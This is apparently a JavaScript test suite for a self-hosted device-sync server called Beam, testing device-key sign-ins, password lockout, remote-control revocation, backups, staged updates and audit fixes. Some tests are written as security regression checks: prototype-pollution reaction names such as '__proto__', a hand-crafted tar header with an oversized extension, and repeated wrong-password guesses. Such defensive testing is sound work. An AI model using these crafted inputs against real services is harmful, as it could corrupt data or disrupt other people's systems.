    const pair = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    r = await s.req('GET', '/api/me', { headers: { Authorization: `Bearer ${pair}`, 'X-Beam-Device-Id': shopId, 'X-Beam-Platform': 'windows', ...from('100.64.91.21') } });
    assert.ok(r.status === 200 && r.json.you !== shopId, 'a pairing link');
    await post(s, '/api/password', { password: 'dk claim pass' }, phone);
    r = await post(s, '/api/login', { secret: 'dk claim pass', client: 'app', deviceId: shopId, platform: 'windows' }, from('100.64.91.22'));
    assert.ok(r.status === 200 && r.json.you !== shopId, 'the password');
    r = await post(s, '/api/login', { secret: 'dk claim pass', client: 'app', deviceId: shopId, platform: 'windows' }, { ...from(RC_NET.shop.ip4), 'X-Beam-Device-Key': KEY });
    assert.equal(r.json.you, shopId, 'the password, with the key');
    const lr = (await post(s, '/api/login-requests', { name: 'Shop Desktop', platform: 'windows', deviceId: shopId }, from('100.64.91.23'))).json;
    await post(s, '/api/login-requests/approve', { code: lr.code }, phone);
    const approved = (await s.req('GET', `/api/login-requests/${lr.id}`, { headers: { 'X-Beam-Login-Secret': lr.secret } })).json.key;
    r = await s.req('GET', '/api/me', { headers: { Authorization: `Bearer ${approved}`, 'X-Beam-Device-Id': shopId, 'X-Beam-Platform': 'windows', ...from('100.64.91.23') } });
    assert.ok(r.status === 200 && r.json.you !== shopId, 'an approved request');
    assert.match(s.out, /A sign-in \(automatic\) named the device id of Shop Desktop without its device key: it gets a device of its own/);
    // A device from before 1.6 (no key yet) signed in by Tailscale identity. (2026-11-05, the review's H1) Another such
    // sign-in that names it gets a device of its own (it has a sign-in already; until then it got its id, and approving
    // the device approved it too); the app's own sign-in sets its key.
    const camera = () => post(s, '/api/autopair', { client: 'app', deviceId: 'dkold000001', name: 'Camera PC', platform: 'windows' }, viaServe(RC_NET.fresh.ip4, RC_USER));
    const own2 = await camera();
    const taken = await camera();
    assert.equal(own2.json.you, 'dkold000001');
    assert.notEqual(taken.json.you, 'dkold000001', 'not the device that has a sign-in');
    const signedIn = (res, key) => ({ Authorization: `Bearer ${res.json.key}`, 'X-Beam-Device-Id': 'dkold000001', 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'bcbcbcbcbcbcbcbc', 'X-Beam-Device-Key': key, ...from(RC_NET.fresh.ip4) });
    assert.equal((await s.req('GET', '/api/me', { headers: signedIn(own2, deviceKey()) })).status, 200, "the app's own sign-in sets it");
  } finally { await t.stop(); }
});

test('1.6 Device keys: a reinstalled app (new id, new key) keeps its own key; the old install\'s sign-ins are not bound to it', async () => {
  const t = await rcSetup('dk-merge');
  try {
    const { s, phone, pc, status, rc } = t;
    const OLD = deviceKey();
    const NEW = deviceKey();
    const base = { 'X-Beam-Device': 'Shop Desktop', 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'adadadadadadadad', 'X-Beam-App-Version': '1.6.0', ...from(RC_NET.shop.ip4) };
    const pairOld = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    const oldApp = { ...base, Authorization: `Bearer ${pairOld}`, 'X-Beam-Device-Id': 'dkold000002', 'X-Beam-Device-Key': OLD };
    assert.equal((await s.req('GET', '/api/me', { headers: oldApp })).status, 200);
    const oldEv = await openEvents(s.port, oldApp);
    await oldEv.wait('hello');
    oldEv.close();
    await sleep(300);
    const pairNew = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    const newApp = { ...base, Authorization: `Bearer ${pairNew}`, 'X-Beam-Device-Id': 'dknew000002', 'X-Beam-Device-Key': NEW };
    assert.equal((await s.req('GET', '/api/me', { headers: newApp })).status, 200);
    await waitFor(() => /Linked "Shop Desktop" to "Shop Desktop" \(reinstalled app\)/.test(s.out), 5000);
    const r = await s.req('GET', '/api/me', { headers: oldApp });
    assert.deepEqual([r.status, r.json.reason], [403, 'device-key'], "the old install's sign-in now names the new device, whose key it doesn't have");
    // Remote control: the new app's sign-in is key-bound; the old one (in a page, without the key) isn't.
    await status(pc, { remoteControl: true });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    const start = h => s.req('POST', '/api/rc/sessions', { headers: { 'Content-Type': 'application/json', ...h }, body: '{"device":"rcdesk00001"}' });
    const page = (tok, extra = {}) => ({ Cookie: `beam_key=${tok}`, 'X-Beam-Device-Id': 'dknew000002', 'X-Beam-Platform': 'windows', ...sameOrigin, ...from(RC_NET.shop.ip4), ...extra });
    let res = await start(page(pairOld));
    assert.deepEqual([res.status, res.json.reason], [403, 'device-key'], 'no key');
    res = await start(page(pairOld, { 'X-Beam-Device-Key': NEW }));
    assert.deepEqual([res.status, res.json.reason], [403, 'sign-in'], 'the new key, but an old sign-in never used with it');
    res = await start(page(pairNew, { 'X-Beam-Device-Key': NEW }));
    assert.equal(res.status, 201, `the new app's viewer window: ${res.body}`);
    await rc('POST', `sessions/${res.json.id}/end`, pc);
    pcEv.close();
  } finally { await t.stop(); }
});
test('1.6 Sign-ins with a device token or the master key don\'t count against the password limits', async () => {
  const s = await startServer('login-limit', 8791);
  try {
    const K = s.key;
    await post(s, '/api/password', { password: 'limit pass one' }, app(K, 'limitadmin1'));
    // An app's own token, as the Android viewer uses it to get its page's cookie: 40 times in a row.
    const token = (await post(s, '/api/login', { secret: K, client: 'app', deviceId: 'limitapp001', platform: 'android' }, from('100.64.92.1'))).json.key;
    assert.match(token, /^bt_/);
    for (let i = 0; i < 40; i++) {
      const r = await post(s, '/api/login', { secret: token }, { ...sameOrigin, Cookie: 'beam_device_id=limitapp001', ...from('100.64.92.1') });
      assert.equal(r.status, 204, `token sign-in ${i + 1}: ${r.status}`);
    }
    for (let i = 0; i < 5; i++) assert.equal((await post(s, '/api/login', { secret: K, client: 'app' }, from('100.64.92.1'))).status, 200, 'the master key');
    // The password limits are untouched: the password works, and wrong guesses from one address still lock it.
    assert.equal((await post(s, '/api/login', { secret: 'limit pass one' }, { ...sameOrigin, ...from('100.64.92.1') })).status, 204, 'the password');
    const guesses = [];
    for (let i = 0; i < 6; i++) guesses.push((await post(s, '/api/login', { secret: `wrong guess ${i}` }, { ...sameOrigin, ...from('100.64.92.2') })).status);
    assert.deepEqual(guesses, [403, 403, 403, 403, 403, 429], 'five wrong passwords, then the address waits');
    assert.equal((await post(s, '/api/login', { secret: token }, { ...sameOrigin, Cookie: 'beam_device_id=limitapp001', ...from('100.64.92.2') })).status, 204,
      "a valid token isn't held up by that address's wrong passwords");
  } finally { await s.stop(); }
});

test('1.6 Remote control: signing out one sign-in ends only the sessions it takes part in', async () => {
  const t = await rcSetup('rc-revoke-one');
  try {
    const { s, laptop, phone, rc } = t;
    // The PC is a Beam app for Windows with its own (key-bound) sign-in.
    const KEY = deviceKey();
    const pcPair = (await s.req('GET', '/api/pair', { headers: laptop })).json.key;
    const pcApp = { Authorization: `Bearer ${pcPair}`, 'X-Beam-Device-Id': 'rvdesk00001', 'X-Beam-Device': 'Den PC', 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'aeaeaeaeaeaeaeae', 'X-Beam-App-Version': '1.6.0', 'X-Beam-Device-Key': KEY, ...from(RC_NET.shop.ip4) };
    assert.equal((await t.status(pcApp, { remoteControl: true })).status, 204);
    const pcEv = await openEvents(s.port, pcApp, '/api/events?mode=background');
    await pcEv.wait('hello');
    // The phone has two sign-ins: its app's own (A, a pairing link), and its viewer page's (B, made from A).
    const tokenA = (await s.req('GET', '/api/pair', { headers: laptop })).json.key;
    const phoneApp = { ...phone, Authorization: `Bearer ${tokenA}` };
    assert.equal((await s.req('GET', '/api/me', { headers: phoneApp })).status, 200);
    const pageLogin = await post(s, '/api/login', { secret: tokenA }, { ...sameOrigin, Cookie: 'beam_device_id=rcphone0001' });
    const page = { Cookie: `beam_key=${cookieValue(pageLogin)}; beam_device_id=rcphone0001`, 'X-Beam-Platform': 'android', ...sameOrigin, ...from(RC_NET.phone.ip6) };
    const startWith = h => s.req('POST', '/api/rc/sessions', { headers: { 'Content-Type': 'application/json', ...h }, body: '{"device":"rvdesk00001"}' });
    let r = await startWith(page);
    assert.equal(r.status, 201, r.body);
    let id = r.json.id;
    assert.equal((await rc('POST', `sessions/${id}/lease`, pcApp)).status, 200);
    const stillOn = async () => (await rc('GET', 'sessions', laptop)).json.sessions.some(x => x.id === id);
    // Signing out A (not the session's sign-in) leaves the session on; signing out B ends it.
    assert.equal((await s.req('POST', '/api/logout', { headers: phoneApp })).status, 204);
    await sleep(200);
    assert.ok(await stillOn(), 'signing out another sign-in of the phone leaves it on');
    assert.ok(!pcEv.events.some(e => e.event === 'rc-end'));
    assert.equal((await s.req('POST', '/api/logout', { headers: page })).status, 204);
    assert.equal((await pcEv.wait('rc-end', d => d.id === id, 1000)).data.reason, 'revoked');
    assert.ok(!(await stillOn()));
    // The PC's side: another sign-in of the PC (its web view's) leaves it on; the one its app acts with ends it.
    r = await t.start(laptop, 'rvdesk00001');
    assert.equal(r.status, 201, r.body);
    id = r.json.id;
    assert.equal((await rc('POST', `sessions/${id}/lease`, pcApp)).status, 200);
    const viewLogin = await post(s, '/api/login', { secret: pcPair }, { ...sameOrigin, Cookie: 'beam_device_id=rvdesk00001', 'X-Beam-Device-Key': KEY });
    assert.equal((await s.req('POST', '/api/logout', { headers: { Cookie: `beam_key=${cookieValue(viewLogin)}`, ...sameOrigin } })).status, 204);
    await sleep(200);
    assert.ok(await stillOn(), "signing out the PC's web view leaves it on");
    assert.equal((await s.req('POST', '/api/logout', { headers: pcApp })).status, 204);
    assert.ok(!(await stillOn()), "signing out the PC app's own sign-in ends it");
    pcEv.close();
  } finally { await t.stop(); }
});

test('1.8.1 Backups: each app keeps its settings here (one per install, the newest three; not for a session-only sign-in), a reinstalled app finds the old install’s; the server backs itself up (now, listed, the newest kept, big files left out) and a backup imports', async () => {
  const dir = path.join(TMP, 'bk-dir');
  fs.rmSync(dir, { recursive: true, force: true });
  const env = { BEAM_BACKUP_DIR: dir, BEAM_BACKUP_KEEP: '2', BEAM_BACKUP_FILES_MB: '1' };
  const t = await rcSetup('backups', { env });
  try {
    const { s, phone } = t;
    const put = (h, body) => s.req('PUT', '/api/devices/me/backup', { headers: json(h), body: JSON.stringify(body) });
    const get = (h, id = 'me') => s.req('GET', `/api/devices/${id}/backups`, { headers: h });
    const base = { 'X-Beam-Device': 'Shop Desktop', 'X-Beam-Platform': 'windows', 'X-Beam-Profile': 'acacacacacacacac', 'X-Beam-App-Version': '1.8.1', ...from(RC_NET.shop.ip4) };
    const pairOld = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    const oldApp = { ...base, Authorization: `Bearer ${pairOld}`, 'X-Beam-Device-Id': 'bkold000001', 'X-Beam-Device-Key': deviceKey() };
    assert.equal((await s.req('GET', '/api/me', { headers: oldApp })).status, 200);
    const oldEv = await openEvents(s.port, oldApp);
    await oldEv.wait('hello');
    oldEv.close();
    const settings = { deviceName: 'Shop Desktop', saveFolder: 'D:\\Beam', hotkeys: { picker: 'Ctrl+Alt+B' } };
    assert.equal((await put(oldApp, { install: 'inst-old-0001', app: 'windows', version: '1.8.1', settings })).status, 204);
    assert.equal((await put(oldApp, { install: 'x', app: 'windows', settings: {} })).status, 400, 'an install id that can’t be');
    assert.equal((await put(oldApp, { install: 'inst-old-0001', app: 'ios', settings: {} })).status, 400, 'an app it doesn’t know');
    assert.equal((await put(oldApp, { install: 'inst-old-0001', app: 'windows', settings: [1] })).status, 400, 'settings are an object');
    assert.equal((await put(oldApp, { install: 'inst-old-0001', app: 'windows', settings: { big: 'x'.repeat(33 * 1024) } })).status, 413, 'at most 32 KB');
    const listed = (await s.req('GET', '/api/devices', { headers: phone })).json.devices.find(d => d.id === 'bkold000001');
    assert.ok(listed.backup?.app === 'windows' && listed.backup.at > 0 && !('settings' in listed.backup), `the device list says when, not what: ${JSON.stringify(listed.backup)}`);
    let b = (await get(phone, 'bkold000001')).json;
    assert.deepEqual([b.name, b.backups.length, b.backups[0].install, b.backups[0].version, b.backups[0].settings], ['Shop Desktop', 1, 'inst-old-0001', '1.8.1', settings], 'another of the owner’s devices reads them');
    assert.match(s.out, /Shop Desktop's Beam app keeps a backup of its settings here now/);
    await post(s, '/api/password', { password: 'backup pass' }, phone);
    const session = cookieValue(await post(s, '/api/login', { secret: 'backup pass', remember: false }, { ...sameOrigin, Cookie: 'beam_device_id=bksession01' }));
    assert.equal((await s.req('GET', '/api/devices/bkold000001/backups', { headers: cookie(session, 'bksession01') })).status, 403, 'not for a session-only sign-in');
    // A reinstall (a new id and key, the same machine and Windows account): linked to the old device, it finds the old
    // install's backup, and keeps it next to its own; the newest three installs are kept.
    const pairNew = (await s.req('GET', '/api/pair', { headers: phone })).json.key;
    const newApp = { ...base, Authorization: `Bearer ${pairNew}`, 'X-Beam-Device-Id': 'bknew000001', 'X-Beam-Device-Key': deviceKey() };
    assert.equal((await s.req('GET', '/api/me', { headers: newApp })).status, 200);
    await waitFor(() => /Linked "Shop Desktop" to "Shop Desktop" \(reinstalled app\)/.test(s.out), 5000);
    b = (await get(newApp)).json;
    assert.deepEqual([b.device, b.backups.map(x => x.install)], ['bknew000001', ['inst-old-0001']], 'the new install finds the old install’s backup');
    assert.equal((await put(newApp, { install: 'inst-new-0001', app: 'windows', settings: { deviceName: 'Shop Desktop' } })).status, 204);
    assert.deepEqual((await get(newApp)).json.backups.map(x => x.install), ['inst-new-0001', 'inst-old-0001'], '...next to its own');
    for (const i of [2, 3]) await put(newApp, { install: `inst-new-000${i}`, app: 'windows', settings: { n: i } });
    assert.deepEqual((await get(newApp)).json.backups.map(x => x.install), ['inst-new-0003', 'inst-new-0002', 'inst-new-0001'], 'the newest three installs');
    // The server's own backups: one now (the files that fit in BEAM_BACKUP_FILES_MB go in, the smallest first: audit
    // B-1, it was all or none), one with the command, one more; the newest two are kept.
    const small = await upload(s, phone, 'photo.jpg', Buffer.alloc(2048, 7));
    const big = await upload(s, phone, 'video.mp4', Buffer.alloc(2 * 1024 * 1024, 8));
    let r = await s.req('POST', '/api/backups', { headers: phone });
    assert.equal(r.status, 201, r.body);
    assert.ok(/^beam-backup-\d{8}-\d{6}\.tar\.gz$/.test(r.json.last.name) && r.json.last.files === false && r.json.last.filesLeftOut === 1 && r.json.dir === dir, `a backup now, without the big file: ${JSON.stringify(r.json.last)}`);
    assert.match(s.out, /Backed up this Beam \(asked by Pixel\): beam-backup-.*, without 1 of its 2 files \(2\.0 MB: backups hold 1\.0 MB of files, the smallest first/);
    await sleep(1100);
    const cli = await runNode(['backup'], serverEnv(8791, s.dir, { ...t.env }));
    assert.equal(cli.code, 0, cli.out);
    assert.match(cli.out, /Saved .*beam-backup-.*\.tar\.gz \(.*\)\. It contains the Beam key: keep it private\./);
    await sleep(1100);
    r = await s.req('POST', '/api/backups', { headers: phone });
    const list = (await s.req('GET', '/api/backups', { headers: phone })).json;
    assert.deepEqual([list.keep, list.hours, list.backups.length, list.backups[0].name], [2, 24, 2, r.json.last.name], 'the newest two are kept');
    assert.deepEqual(fs.readdirSync(dir).filter(n => !n.startsWith('.')).length, 2, '...and only they are in the folder');
    assert.match(s.out, /Removed 1 old backup \(the newest 2 are kept\)/);
    assert.equal((await s.req('GET', '/api/backups', { headers: cookie(session, 'bksession01') })).status, 403, 'not for a session-only sign-in');
    // (audit B-3/S-3) the metrics and the activity log: the same rule as backups
    assert.equal((await s.req('GET', '/api/metrics', { headers: cookie(session, 'bksession01') })).status, 403, 'metrics: not for a session-only sign-in');
    assert.equal((await s.req('GET', '/api/logs', { headers: cookie(session, 'bksession01') })).status, 403, 'the activity log: not for a session-only sign-in');
    assert.equal((await s.req('GET', '/api/metrics', { headers: phone })).status, 200, 'metrics for a lasting sign-in');
    const logLines = (await s.req('GET', '/api/logs?lines=5', { headers: phone })).json.lines;
    assert.ok(logLines.length === 5 && /Backed up this Beam/.test(logLines.join('\n')), `the activity log's newest lines: ${JSON.stringify(logLines)}`);
    // It imports (the existing import) into an empty data folder: the apps' settings backups come along.
    const into = path.join(TMP, 'bk-restore');
    fs.rmSync(into, { recursive: true, force: true });
    const imp = await runNode(['import', path.join(dir, list.backups[0].name)], serverEnv(8792, into));
    assert.equal(imp.code, 0, imp.out);
    const restored = JSON.parse(fs.readFileSync(path.join(into, 'data', 'devices.json'), 'utf8'));
    assert.deepEqual(restored.bknew000001.backups.map(x => x.install), ['inst-new-0003', 'inst-new-0002', 'inst-new-0001'], 'the apps’ backups are in it');
    const restoredItems = JSON.parse(fs.readFileSync(path.join(into, 'data', 'items.json'), 'utf8'));
    assert.ok(restoredItems.some(i => i.id === small.id) && !restoredItems.some(i => i.id === big.id), 'the small file is in it, the big one isn\'t');
    assert.ok(fs.existsSync(path.join(into, 'data', 'files', small.id)), "...with the small file's bytes");
  } finally { await t.stop(); }
});

test('AUD (audit 2026-10-04): reactions can’t be object keys; a reinstall needs both apps’ account; a lone missing file is kept; a huge tar header is a damaged archive; `pair` makes the installer a pairing key that signs an app in', async () => {
  let s = await startServer('aud', 8791);
  try {
    const K = s.key;
    const phone = app(K, 'audphone001', 'Phone', 'android', from('100.64.70.1'));
    // B-10
    const t = await post(s, '/api/text', { text: 'react to me', to: [] }, phone);
    for (const bad of ['__proto__', 'constructor', 'prototype']) {
      const r = await s.req('PUT', `/api/items/${t.json.id}/reactions/${encodeURIComponent(bad)}`, { headers: phone });
      assert.equal(r.status, 400, `a reaction called ${bad}: ${r.status} ${r.body}`);
    }
    assert.equal((await s.req('PUT', `/api/items/${t.json.id}/reactions/${encodeURIComponent('👍')}`, { headers: phone })).status, 200, 'an emoji still works');
    // S-2: an older app that never said its account isn't taken over by a new one on the same machine
    assert.equal((await s.req('GET', '/api/me', { headers: app(K, 'audpcold001', 'Office PC', 'windows', from('100.64.70.2')) })).status, 200);
    await sleep(50);
    assert.equal((await s.req('GET', '/api/me', { headers: app(K, 'audpcnew001', 'Office PC', 'windows', { ...from('100.64.70.2'), 'X-Beam-Profile': 'abababababababab' }) })).status, 200);
    const pcs = (await s.req('GET', '/api/devices', { headers: phone })).json.devices.filter(d => d.name === 'Office PC').map(d => d.id).sort();
    assert.deepEqual(pcs, ['audpcnew001', 'audpcold001'], 'not merged');
    await waitFor(() => /Didn't take "Office PC" over as a reinstall of "Office PC": the older app didn't say which Windows account it's for/.test(s.out), 3000);
    // B-6: the only file item, its file gone at the next start: kept (is the volume there?), not dropped
    const file = await upload(s, phone, 'only.bin', Buffer.alloc(1000, 3));
    await s.stop();
    fs.rmSync(path.join(s.data, 'files', file.id), { force: true });
    s = await startServer('aud', 8791, { keep: true });
    const listed = (await s.req('GET', '/api/items', { headers: phone })).json.items.map(i => i.id);
    assert.ok(listed.includes(file.id), 'the lone file item is kept');
    assert.match(s.out, /None of the 1 stored file is in .*Keeping its entry/);
  } finally { await s.stop(); }

  // S-11: a tar header extension far past anything real is a damaged archive (not a 2 MB allocation)
  const header = Buffer.alloc(512);
  header.write('PaxHeaders/x', 0, 'latin1');
  header.write('0000644\0', 100, 'latin1');
  header.write('0000000\0', 108, 'latin1');
  header.write('0000000\0', 116, 'latin1');
  header.write((2 * 1024 * 1024).toString(8).padStart(11, '0') + '\0', 124, 'latin1');
  header.write('00000000000\0', 136, 'latin1');
  header.write('x', 156, 'latin1');
  header.write('ustar\u000000', 257, 'latin1');
  header.fill(' ', 148, 156);
  let sum = 0;
  for (const b of header) sum += b;
  header.write(sum.toString(8).padStart(6, '0') + '\0 ', 148, 'latin1');
  const crafted = path.join(TMP, 'aud-huge-header.tar.gz');
  fs.writeFileSync(crafted, zlib.gzipSync(Buffer.concat([header, Buffer.alloc(1024)])));
  const into = path.join(TMP, 'aud-import');
  fs.rmSync(into, { recursive: true, force: true });
  const imp = await runNode(['import', crafted], serverEnv(8792, into));
  assert.notEqual(imp.code, 0, imp.out);
  assert.match(imp.out, /a header extension is too big/);

  // I-1: `node server.js pair` (the installer's way, the server stopped) makes a pairing key; an app signing in with it
  // keeps it as its own sign-in
  const pairDir = path.join(TMP, 'aud-pair');
  fs.rmSync(pairDir, { recursive: true, force: true });
  fs.mkdirSync(path.join(pairDir, 'data'), { recursive: true });
  const made = await runNode(['pair'], serverEnv(8793, pairDir));
  assert.equal(made.code, 0, made.out);
  const pairKey = /[?&]key=(bp_[A-Za-z0-9_-]+)/.exec(made.out)?.[1];
  assert.ok(pairKey, `a pairing key in what pair printed: ${made.out.slice(0, 200)}`);
  const p = await startServer('aud-pair', 8793, { keep: true });
  try {
    const pcApp = app(pairKey, 'audinstall01', 'New PC', 'windows', { ...from('100.64.70.3'), 'X-Beam-Profile': 'efefefefefefefef' });
    assert.equal((await p.req('GET', '/api/me', { headers: pcApp })).status, 200, 'the app signs in with the pairing key');
    assert.equal((await p.req('GET', '/api/me', { headers: pcApp })).status, 200, '...and keeps it as its sign-in');
  } finally { await p.stop(); }
});

// ---------------------------------------------------------------- 1.35.2: the 2026-11-21 audit

test('1.35.2 one Beam per data folder: a second server on the same data stops before reading or cleaning anything (an upload in progress and a one-shot file stay as they are); after the first one ends, a new one starts', async () => {
  const s = await startServer('lock1352', 8796);
  try {
    const K = s.key;
    const pc = app(K, 'lockpc01352', 'Shop Desktop', 'windows', from('100.64.38.2'));
    assert.equal((await s.req('GET', '/api/me', { headers: pc })).status, 200);
    // an upload under way: 3 MB of 8 sent
    const size = 8 * 1024 * 1024;
    const data = crypto.randomBytes(size);
    let r = await post(s, '/api/uploads', { name: 'big.bin', size, to: [] }, pc);
    assert.equal(r.status, 201, r.body);
    const id = r.json.id;
    r = await s.req('PUT', `/api/uploads/${id}?offset=0`, { headers: { ...pc, 'Content-Type': 'application/octet-stream' }, body: data.subarray(0, 3 * 1024 * 1024) });
    assert.equal(r.status, 200, r.body);
    const part = path.join(s.data, 'uploads', `${id}.part`);
    const before = fs.statSync(part).size;
    const filesBefore = fs.readdirSync(path.join(s.data, 'files')).sort();
    // a second server on the same data, another port (worse than the same one: both would serve) and the same port
    for (const port of [8797, 8796]) {
      const second = await runNode([], serverEnv(port, s.dir), { timeout: 20000 });
      assert.equal(second.code, 78, `port ${port}: ${second.out}`);
      assert.match(second.out, /Another Beam is already running on .+: this one stops without touching it/);
      assert.doesNotMatch(second.out, /goes on from its last saved point|no item refers to|is running on port/);
    }
    assert.equal(fs.statSync(part).size, before, 'the upload in progress wasn’t cut back');
    assert.ok(!fs.readdirSync(s.data).some(f => /lock/i.test(f)), 'no lock file in the data folder (a copy of it would fail on a socket)');
    assert.deepEqual(fs.readdirSync(path.join(s.data, 'files')).sort(), filesBefore);
    // the upload goes on and is stored as sent
    r = await s.req('PUT', `/api/uploads/${id}?offset=${3 * 1024 * 1024}`, { headers: { ...pc, 'Content-Type': 'application/octet-stream' }, body: data.subarray(3 * 1024 * 1024) });
    assert.equal(r.status, 201, r.body);
    assert.ok(fs.readFileSync(path.join(s.data, 'files', id)).equals(data), 'byte for byte');
    // a command sees the running one by its lock, and doesn't touch its data
    const imp = await runNode(['import', path.join(TMP, 'nothing.tar.gz'), '--force'], serverEnv(8797, s.dir), { timeout: 60000 });
    assert.notEqual(imp.code, 0);
    assert.match(imp.out, /Beam is running on /);
    assert.ok(fs.existsSync(path.join(s.data, 'items.json')), 'its data left where it is');
  } finally { await s.stop(); }
  // once it ended (its lock with it), a new one starts on that folder
  const again = await startServer('lock1352', 8796, { keep: true });
  try {
    assert.equal((await again.req('GET', '/api/hello')).status, 200);
  } finally { await again.stop(); }
});

test('1.35.2 updates one PC at a time: another PC running the build meanwhile becomes the first; a first PC that went offline before its minutes hands it to another', async () => {
  const s = await startServer('stage1352', 8794);
  try {
    const K = s.key;
    const v = version => ({ 'X-Beam-App-Version': version });
    const own = app(K, 'hostpc01352', 'Office PC', 'windows', v('1.13.0')); // (this server's own PC)
    const shop = app(K, 'shoppc01352', 'Shop Desktop', 'windows', { ...v('1.13.0'), ...from('100.64.39.2') });
    const cam = app(K, 'campc001352', 'Office Desktop', 'windows', { ...v('1.13.0'), ...from('100.64.39.4') });
    const streams = {};
    for (const [name, h] of [['own', own], ['shop', shop], ['cam', cam]]) { streams[name] = await openEvents(s.port, h); await streams[name].wait('hello'); }
    const publish = version => {
      fs.writeFileSync(path.join(s.dist, 'Beam.exe'), crypto.randomBytes(2000));
      fs.writeFileSync(path.join(s.dist, 'Beam.exe.json'), JSON.stringify({ version }));
    };
    const rollout = async () => (await s.req('GET', '/api/settings', { headers: shop })).json.rollout;
    // 1. this server's own PC first, as before; Office Desktop takes it anyway (it asked) and runs it: it's the first
    //    one now, and the others get it after its minutes
    publish('1.14.0');
    await streams.own.wait('app-update', d => d.windows?.version === '1.14.0', 10000);
    assert.equal((await s.req('GET', '/api/me', { headers: { ...cam, ...v('1.14.0') } })).status, 200);
    await waitFor(() => /Office Desktop runs Windows 1\.14\.0: the other PCs get it at/.test(s.out), 5000);
    assert.equal((await rollout()).pilotName, 'Office Desktop');
    await streams.shop.wait('app-update', d => d.windows?.version === '1.14.0', 6000);
    // 2. the first PC runs 1.15.0 and goes offline before its minutes (a laptop asleep): another online PC tries it
    //    first (it used to hold every other PC until it was back), then the last one gets it
    publish('1.15.0');
    await streams.own.wait('app-update', d => d.windows?.version === '1.15.0', 10000);
    assert.equal((await s.req('GET', '/api/me', { headers: { ...own, ...v('1.15.0') } })).status, 200);
    await waitFor(() => /Office PC runs Windows 1\.15\.0/.test(s.out), 5000);
    streams.own.close();
    const next = await waitFor(() => /Windows 1\.15\.0: Office PC went offline before it had run it for .+; offering it to (Shop|Camera) Desktop first instead/.exec(s.out), 8000);
    const [h, other] = next[1] === 'Shop' ? [shop, 'cam'] : [cam, 'shop'];
    assert.equal((await s.req('GET', '/api/me', { headers: { ...h, ...v('1.15.0') } })).status, 200);
    await streams[other].wait('app-update', d => d.windows?.version === '1.15.0', 8000);
    for (const st of Object.values(streams)) st.close();
  } finally { await s.stop(); }
});

test('1.35.2 updates one PC at a time: a PC in a remote control session (either side) isn’t the first while another can be (2026-11-20: 1.27.1 waited 2 h 40 min on two PCs controlling each other)', async () => {
  const t = await rcSetup('rc-pilot1352');
  try {
    const { s, pc, laptop, status, start } = t;
    await status(pc, { remoteControl: true, locked: false });
    const ev = {};
    for (const [n, h] of [['pc', pc], ['laptop', laptop], ['other', t.other]]) { ev[n] = await openEvents(s.port, h); await ev[n].wait('hello'); }
    const r = await start(laptop);
    assert.equal(r.status, 201, r.body);
    fs.writeFileSync(path.join(s.dist, 'Beam.exe'), crypto.randomBytes(2000));
    fs.writeFileSync(path.join(s.dist, 'Beam.exe.json'), JSON.stringify({ version: '1.7.0' }));
    await ev.other.wait('app-update', d => d.windows?.version === '1.7.0', 10000);
    assert.match(s.out, /Windows 1\.7\.0: offered to Other PC first/);
    assert.ok(!ev.pc.events.some(e => e.event === 'app-update') && !ev.laptop.events.some(e => e.event === 'app-update'), 'not the two in the session');
    for (const e of Object.values(ev)) e.close();
  } finally { await t.stop(); }
});

// ---------------------------------------------------------------- 1.35.1

test('1.35.1 a power loss on a PC that runs HW Blackbox: its alert waits for HW Blackbox’s report while the app is connected, says when it really went down and what the power supply read; without it in time, as before; nobody signed in: at once, and the report follows', async () => {
  const s = await startServer('pl1351', 8796);
  try {
    const K = s.key;
    const pc = app(K, 'hwbpl001351', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.27.1', ...from('100.64.36.2') });
    const office = app(K, 'office01351', 'Office Desktop', 'windows', { 'X-Beam-App-Version': '1.27.1', ...from('100.64.36.3') });
    const plain = app(K, 'plainpc1351', 'Robin Laptop', 'windows', { 'X-Beam-App-Version': '1.27.1', ...from('100.64.36.5') });
    const phone = app(K, 'phone001351', 'Robin Phone', 'android', { 'X-Beam-App-Version': '1.20.1', ...from('100.64.36.4') });
    for (const h of [pc, office, plain, phone]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    const put = (h, body) => s.req('PUT', '/api/devices/me/status', { headers: json(h), body: JSON.stringify(body) });
    const powerAlerts = async () => (await s.req('GET', '/api/alerts', { headers: phone })).json.alerts.filter(a => a.kind === 'powerLoss');
    const clock = ms => new Date(ms).toLocaleTimeString('en-US', { hour: 'numeric', minute: '2-digit', second: '2-digit' });
    const H = 3600e3;
    // Shop Desktop and Office Desktop run HW Blackbox (their last reports: an older power-off)
    const old = Date.now() - 40 * 86400e3;
    for (const h of [pc, office]) assert.equal((await put(h, { hwBlackbox: { version: '1.1.3', counts: { ok: 18 }, powerOff: { up: old, down: old - 9000 } } })).status, 204);
    // 1. back from a power loss with its app connected (someone signed in): no alert yet ...
    const ev = await openEvents(s.port, pc);
    await ev.wait('hello');
    const lost = Date.now() - 20 * 60e3;
    let r = await post(s, '/api/devices/me/history', { events: [started(lost), unclean(lost + 3000), signedIn(lost + 60e3)] }, pc);
    assert.equal(r.status, 200, r.body);
    await waitFor(() => /Shop Desktop is back from a power-off: its alert waits up to 2 s for HW Blackbox's report of it/.test(s.out));
    assert.equal((await powerAlerts()).length, 0, 'held');
    // ... until HW Blackbox's report of it comes with the status: one alert, with its last reading and the rails
    const down = lost - 9200;
    assert.equal((await put(pc, { hwBlackbox: { version: '1.1.3', counts: { warn: 1, ok: 17 }, powerOff: { up: lost + 20e3, down, rails: { v12: 12.168, v5: 5.07, v33: 3.346 } } } })).status, 204);
    let pa = await waitFor(async () => { const a = await powerAlerts(); return a.length && a; });
    assert.equal(pa.length, 1);
    assert.equal(pa[0].level, 'warn');
    assert.match(pa[0].text, /^Shop Desktop went down without warning .*\(it lost power or froze\) and started again at [^.]+\. /);
    assert.ok(pa[0].text.endsWith(` HW Blackbox's last reading before it went down was at ${clock(down)}; the power supply then: 12 V rail 12.17 V, 5 V 5.07 V, 3.3 V 3.35 V.`), pa[0].text);
    await sleep(2000);
    assert.equal((await powerAlerts()).length, 1, 'once');
